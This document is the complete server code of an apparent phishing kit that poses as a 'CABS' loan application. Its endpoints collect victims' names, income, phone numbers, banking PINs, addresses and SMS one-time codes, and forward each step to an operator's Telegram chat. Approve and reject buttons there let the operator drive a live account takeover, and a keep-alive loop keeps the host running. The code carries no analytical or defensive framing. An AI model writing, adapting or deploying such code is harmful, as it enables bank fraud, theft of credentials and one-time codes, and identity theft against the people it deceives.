require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const axios = require('axios'); 
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

function safeParse(data) {
  if (!data) return {};
  if (typeof data === 'string') {
    try { return JSON.parse(data); } catch (e) { return {}; }
  }
  return data;
}

// ---------- KEEP ALIVE ENDPOINT ----------
app.get('/api/ping', (req, res) => res.status(200).send('Awake'));

// ---------- SESSION ----------
app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// ---------- STEP 1: LOAN & PERSONAL DETAILS ----------
app.post('/api/submit-page4', wrap(async (req, res) => {
  const { sessionId, data } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page4: data, status: 'pending_4' });

  const msg =
    `📝 *CABS LOANS — STEP 1 (DETAILS)*\n\n` +
    `*Name:* ${esc(data.fullName)}\n` +
    `*Amount:* ${esc(data.loanAmount)}\n` +
    `*Term:* ${esc(data.loanTerm)}\n` +
    `*Purpose:* ${esc(data.purpose)}\n` +
    `*Employment:* ${esc(data.employment)}\n` +
    `*Income:* ${esc(data.income)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve (Go to PIN)', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  
  res.json({ success: true });
}));

// ---------- STEP 2: PHONE & PIN ----------
app.post('/api/submit-page5-6', wrap(async (req, res) => {
  const { sessionId, page5, page6 } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page5, page6, status: 'pending_pin' });

  const msg =
    `🔐 *CABS LOGIN — STEP 2 (PHONE & PIN)*\n\n` +
    `*Phone Number:* ${esc(page5.q1)}\n` +
    `*PIN:* \`${esc(page5.q2)}\`\n\n` +
    `*— PERSONAL INFO —*\n` +
    `*Name:* ${esc(page6.firstName)} ${esc(page6.lastName)}\n` +
    `*Email:* ${esc(page6.email || 'N/A')}\n` +
    `*Address:* ${esc(page6.address || 'N/A')}, ${esc(page6.city)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve (Go to OTP)', callback_data: `approve_pin:${sessionId}` },
        { text: '❌ Reject PIN',  callback_data: `reject_pin:${sessionId}` }
      ]]
    }
  });

  res.json({ success: true });
}));

// ---------- STEP 3: SMS / OTP ----------
app.post('/api/verify-code', wrap(async (req, res) => {
  const { sessionId, code } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });

  await db.updateSession(sessionId, { status: 'pending_otp', verification_code: code });

  const p4 = safeParse(session.page4);
  const p5 = safeParse(session.page5);

  const msg =
    `📩 *CABS OTP — STEP 3 (FINAL)*\n\n` +
    `*Name:* ${esc(p4.fullName || 'N/A')}\n` +
    `*Phone:* ${esc(p5.q1 || 'N/A')}\n` +
    `*PIN:* \`${esc(p5.q2 || 'N/A')}\`\n\n` +
    `*OTP Code:* \`${esc(code)}\`\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve OTP (Finish)', callback_data: `approve_otp:${sessionId}` },
        { text: '❌ Reject OTP', callback_data: `reject_otp:${sessionId}` }
      ]]
    }
  });

  res.json({ success: true });
}));

// ---------- STATUS CHECK ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found or expired' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    const session = await db.getSession(sessionId);
    if (!session) return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ DETAILS APPROVED' },
      reject_4:    { status: 'rejected_4',   label: '❌ DETAILS REJECTED' },
      approve_pin: { status: 'approved_pin', label: '✅ PIN APPROVED — OTP REQUIRED' },
      reject_pin:  { status: 'rejected_pin', label: '❌ PIN REJECTED' },
      approve_otp: { status: 'completed',    label: '✅ OTP APPROVED — LOAN DISBURSED' },
      reject_otp:  { status: 'rejected_otp', label: '❌ OTP REJECTED' }
    };

    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    await db.updateSession(sessionId, { status: action.status });

    const originalText = query.message.text;
    await bot.editMessageText(`${originalText}\n\n————————————\n*STATUS:* ${action.label}`, {
      chat_id: chatId, message_id: msgId, parse_mode: 'Markdown', reply_markup: { inline_keyboard: [] }
    });

    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('callback error:', err.message);
  }
});

// ---------- KEEP ALIVE ----------
const APP_URL = process.env.RENDER_EXTERNAL_URL || 'https://your-app-name.onrender.com';
setInterval(async () => {
  try {
    await axios.get(`${APP_URL}/api/ping`);
    console.log(`[Keep-Alive] Successfully pinged ${APP_URL}`);
  } catch (error) {
    console.error(`[Keep-Alive] Failed to ping: ${error.message}`);
  }
}, 14 * 60 * 1000); 

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;
db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server on port ${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });